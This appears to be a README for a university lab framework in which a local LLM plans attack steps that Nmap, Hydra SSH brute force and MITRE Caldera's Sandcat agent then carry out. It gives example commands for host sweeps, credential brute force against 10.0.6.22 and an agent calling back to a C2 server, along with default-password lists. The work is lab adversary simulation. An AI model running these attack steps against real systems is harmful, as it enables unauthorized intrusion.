# AI-assisted Adversary Planner & Adversary Simulation System

An AI-assisted adversary orchestration framework designed for controlled cybersecurity lab environments.The system
separates state, planning, execution, and feedback to keep the core loop safe and extensible.

This project combines:
1. LLM-assisted planning for decision-making
2. Rule-based validation and execution control for safety
3. Automated reconnaissance(NMap) and foothold establishment
4. MITRE Caldera integration for post-exploitation simulation (build a caldera client and caldera adpater)
5. State-machine-driven attack progression

Instead of directly executing Whatever the commands AI generated, the framework separates the attack lifecycle into:
1. Planning
2. Validation
3. Execution
4. Feedback
5. Reflection

This separation helps make execution easier to trace, validate, and debug during testing.

There are differnet responsibilites of each different layer

| Layer   | Responsibility  |
|  ----  | ----  |
| LLM Planner  | Decide next action family |
| Rule Engine  | Validate safety & constraints |
| Executors     | Execute approved actions|
| State Engine  | Maintain canonical attack state|
| Feedback Loop | Update evidence & progress|
| Reflection Layer | Summarize results for next iteration |

## Key Features
### Before foothold establishment:
**LLM-Assisted Planning**
1. Uses an LLM through Ollama (This project is to use qwen2.5:1.5b)
2. Generates structured JSON decisions
3. Restricts planner outputs to predefined action families
4. Supports validation before execution

**State-Machine-Driven Execution**
1. The attack workflow progresses through explicit phases:
`NO_ACCESS` -> `DISCOVERED` -> `TARGET_SELECTED` -> `ACCESS_ATTEMPTED` -> `FOOTHOLD` -> `OBJECTIV` The more specifc phase state and their details wii be checked in the 
```
class AttackPhase(StrEnum)
```
The system progresses step-by-step instead of executing arbitrary 
Each phase is associated with:
1. expected actions
2. planner validation checks
3. executor routing logic
4. state transition conditions

**Automated Reconnaissance**
1. Nmap-based host discovery
2. Basic service enumeration (22,80,222 and some common port)
3. Candidate host extraction
4. Parsing scan results into structured state data

**Controlled SSH Brute Force**
1. Hydra-based SSH brute-force workflow
2. Tiered credential attempts
3. Limited attempt counts configured for lab environments

**MITRE Caldera Integration**
1. Sandcat agent deployment
2. Agent availability checking
3. Caldera operation triggering
4. Safe objective execution in controlled lab environments

**Feedback Loop After each step:**
 
1. Execution results are processed
2. State facts are updated
3. Planner context is refreshed for the next decision


## System architecture
```
                    +-------------------+
                    |   Attack State    |
                    +-------------------+
                              |
                              v
                    +-------------------+
                    | Phase Evaluator   |
                    +-------------------+
                              |
                              v
                    +-------------------+
                    | Context Builder   |
                    +-------------------+
                              |
                              v
                    +-------------------+
                    | LLM Planner       |
                    +-------------------+
                              |
                              v
                    +-------------------+
                    | Plan Validator    |
                    +-------------------+
                              |
                +-------------+-------------+
                |                           |
                v                           v
      +-------------------+     +-------------------+
      | Kali Executor     |     | Caldera Executor  |
      +-------------------+     +-------------------+
                |                           |
                +-------------+-------------+
                              |
                              v
                    +-------------------+
                    | Feedback Engine   |
                    +-------------------+
                              |
                              v
                    +-------------------+
                    | Reflector         |
                    +-------------------+

```




## Core Components
### Adversary Engine
The engine coordinates the main execution workflow and state progression.
**File:**
```
app/adversary_engine.py
```
**Responsibilities:**
1. Main orchestration loop
2. State progression
3. Planner execution
4. Executor dispatch
5. Feedback integration

### Planner
**File:**
```
planner/simple_phase_planner.py
```
**Responsibilities:**

Build planner prompts
Query the Ollama LLM
Select the next action family
Enforce phase constraints
Return structured planner decisions

Planner decisions use structured JSON:
```json
{
  "phase": "NO_ACCESS",
  "recommended_executor": "kali",
  "recommended_action_family": "scan_environment",
  "target_host_id": null,
  "parameters": {},
  "why": "Need initial environment visibility",
  "expected_evidence": ["candidate_hosts"],
  "fallback_if_failed": "need_more_evidence"
}
```
### State Engine

**Files:**
```
state/models.py
state/simple_state_evaluator.py
```
**Responsibilities:**

1. Store canonical attack facts
2. Track attack progression
3. Maintain monotonic phase transitions
4. Persist evidence and history

**Example tracked facts:**
1. candidate_hosts
2. selected_target
3. foothold_established
4. session_established_confirmed
5. caldera_agent_available
6. objective_completed

### Kali Executor

**File:**
```
executor/kali.py
```
**Responsibilities:**

1. Nmap scanning
2. Service discovery
3. SSH brute-force orchestration
4. Local command execution

Tools used:
1. Nmap
2. Hydra
3. Paramiko

### Caldera Executor

**Files:**
```
executor/caldera.py
executor/caldera_executor_adapter.py
integrations/caldera_agent_client.py
```
**Responsibilities:**

1. Caldera API integration
2. Sandcat deployment
3. Agent verification
4. Operation creation
5. Ability execution
6. Objective verification
7. Feedback Processor

**File:**
```
feedback/feedback_processor.py
```
**Responsibilities:**

1. Normalize executor outputs
2. Convert execution results into state facts
3. Handle failures consistently

### Reflector

File:
```
reflection/reflector.py
```
**Responsibilities:**
```
Summarize outcomes
Generate next-step reasoning
Provide planner context enhancement
6. Project Structure
ai_adversary/
├── app/
│   ├── adversary_engine.py
│   └── main.py
│
├── config/
│   ├── lab_environment.yaml
│   └── lab_loader.py
│
├── core/
│   ├── constants/
│   ├── context_builder.py
│   ├── interfaces.py
│   └── types.py
│
├── executor/
│   ├── kali.py
│   ├── caldera.py
│   ├── caldera_executor_adapter.py
│   └── agent_implanter.py
│
├── planner/
│   ├── simple_phase_planner.py
│   └── plan_validator.py
│
├── llm/
│   └── ollama_llm_provider.py
│
├── integrations/
│   └── caldera_agent_client.py
│
├── feedback/
│   └── feedback_processor.py
│
├── reflection/
│   └── reflector.py
│
├── prompts/
├── state/
├── docs/
└── README.md
```

## Installation
**Clone Repository**
```sh
## clone the code from the Adelaide Uni github
git clone https://github.com/UAdelaide/CyberLab.git

## create and checkout a new local branch
checkout -b feature/290-add-ai-adversary-module-for-automated-attack-planning
### jump to the current project root
cd containers/ai_adversary
```
**Create Virtual Environment**

```
python3 -m venv venv
```

Linux/macOS:

```
source venv/bin/activate
```

***Install Dependencies***
```
pip install -r requirements.txt
```
**System Requirements**

The following tools must exist on the system path:
1. nmap
2. hydra
3. python3
4. docker
5. ollama

**Environment Configuration**

Configurate `.env`
```
cp .env.example .env
```
```yml
ENVIRONMENT=DEV 
CALDERA_BASE_URL=http://localhost:8888
CALDERA_API_ACCESS=red
CALDERA_API_KEY=replace_with_your_red_api_key
OLLAMA_BASE_URL=http://localhost:11434
CALDERA_ADVERSARY_ID=9642748e-180a-4f28-9082-197cd9194ef3
CALDERA_PLANNER_ID=aaa7c857-37a0-4c4a-85f7-4e9f7f30e31a
CALDERA_SOURCE_ID=ed32b9c3-9593-4c33-b0db-e2007315096b
```
During development, operations could be created successfully but fail to generate executable links or complete correctly inside Caldera.

To stabilize operation execution, the project explicitly configures:

- `CALDERA_ADVERSARY_ID`
- `CALDERA_PLANNER_ID`
- `CALDERA_SOURCE_ID`

These values allow the system to create fully configured Caldera operations programmatically after a foothold has been established.

Without these identifiers, operations may start without valid ability scheduling or required execution context.

CALDERA_API_KEY can be found in `conf/local.yml` in caldera, and the field is called `api_key_red`

`CALDERA_BASE_URL` should be configured as the reachable address of your Caldera server.

This is important because the Caldera agent running on the victim machine must connect back to the Caldera server. Therefore, do not use `localhost` unless the agent and Caldera server are running on the same machine. For example, in the AWS lab:

```env
CALDERA_BASE_URL=http://10.0.7.21:8888
```
Alos you should change ENVIRONMENT to `PRODUCTION` mode when running the project in the  AWS lab.
**Lab Environment Configuration**

**File:**
```
config/lab_environment.yaml
```
**Example:**

```yaml
environment_name: phase1-demo-lab
attack_id: phase1-lab-demo
objective: create demo marker file
objective_type: foothold_then_objective
artifacts_directory: state/artifacts


objective_constraints:
  no_rescan_after_target_selection: true


bruteforce:
  ssh:
    port: 22
    service: ssh


    tier1:
      usernames: ["victim", "admin"]
      passwords: ["victim", "admin", "password"]


    tier2:
      usernames: ["root", "alice"]
      passwords: ["root123", "alice123"]
```
## Running the System
1. Start Ollama
2. ollama serve
3. Pull Model
4. ollama pull qwen2.5:1.5b
5. Example Docker deployment of starting Caldera inside the Docker

```
docker run -p 8888:8888 \
           -p 7010:7010 \
           -p 7011:7011/udp \
           -p 7012:7012 \
           caldera:latest
```
Actually, if you run the project on the aws server, those tasks will be executed sequentially. You can also use the following commands to check whether Caldera and Ollama are running correctly:
```
curl http://localhost:8888    #check the caldera
curl http://localhost:11434/api/tags #check if you pulled the model or not
```
The first command checks whether Caldera is reachable.
The second command checks whether Ollama is running and whether the model has been pulled successfully.
**Run the Orchestrator**
```
python -m app.main
```
## Example Workflow

Step 1 — Reconnaissance

The engine launches Nmap scans:

nmap -sn 10.0.6.0/24

Results are parsed into structured state facts.

Step 2 — Target Selection

Planner chooses the most valuable host.

Example reasoning:

Host exposes SSH on port 22.
Likely candidate for bounded credential testing.
Step 3 — Bounded Brute Force

Hydra attempts limited credentials:

hydra -L users.txt -P passwords.txt ssh://10.0.6.22

If successful:

session established
foothold confirmed
phase transitions to FOOTHOLD
Step 4 — Caldera Agent Deployment

Sandcat agent is downloaded and executed.

Example:

./sandcat -server http://10.0.6.21:8888 -group red
Step 5 — Objective Execution

Caldera launches a safe operation:

mkdir -p /tmp/test && echo OBJECTIVE_DONE > /tmp/test/demo

## Planner Design

The planner uses the following parameters to determine the next action.
1. current state facts
2. previous execution results
3.phase constraints
4. objective information

The planner itself does NOT directly execute commands, instead:

1. LLM suggests next action family
2. Validator checks safety
3. Executor performs approved actions only

This separation keeps execution constrained to predefined workflows and executors.

## State Machine

The attack lifecycle is intentionally monotonic.

NO_ACCESS
    ↓
FOOTHOLD
    ↓
OBJECTIVE

Phase regression is not allowed.

This makes state progression easier to debug and track during execution.

## Caldera Integration

The project integrates with MITRE Caldera for controlled post-exploitation simulation.

Capabilities include:

1. Agent deployment
2. Beacon verification
3. Ability execution
4. Operation management
4. Safe objective validation

Supported agent:

```Sandcat```

Typical ports:

| Port |	Purpose |
|---|---|
|8888|	Web UI/API|
|7010	|TCP tunnel|
|7011|	UDP|
|7012	|TCP|

## Logging & Observability

The engine is heavily log-driven.

Example:

[AdversaryEngine] Step 3
[PLANNER] phase=NO_ACCESS
[PLANNER] action=bruteforce_login
[EXECUTOR] kali
[TARGET] 10.0.6.22

The logging pipeline is mainly used for:

debugging execution
tracing planner decisions
tracking state transitions

## Safety Constraints

This project is intentionally restricted.

1. Implemented Constraints
2. Controlled lab environments only
3. **Tier-limited brute force**
4. Safe allowlisted actions
5. No unrestricted command execution
6. Explicit state validation
7. Structured planner outputs
8. Bounded executor behavior
9. SSH Brute Force Limits

Only two tiers are allowed:

| Tier	| Purpose |
| ---- | ---- |
|Tier 1	| Minimal low-volume attempt|
|Tier 2 |	Controlled follow-u|p

No Tier 3 exists by design.

## Example Logs
Planner Decision
{
  "phase": "NO_ACCESS",
  "recommended_executor": "kali",
  "recommended_action_family": "scan_environment",
  "why": "Need visibility into reachable hosts"
}
Successful Foothold
[EXECUTOR] SSH login successful
[STATE] foothold_established=true
[STATE] phase transitioned to FOOTHOLD
Caldera Objective
[CALDERA] Operation started
[CALDERA] Objective marker verified
[STATE] objective_completed=true

## Future Improvements

Possible future improvements:

Web vulnerability integration via OWASP ZAP
Improved Caldera workflow handling
Additional executor support
Better logging and error handling
Expanded planner context management

## Research Direction

This project combines:

LLM-assisted planning
adversary simulation
state-machine-based execution
cybersecurity lab automation

The current implementation focuses on integrating LLM-based planning with controlled execution inside a lab environment.

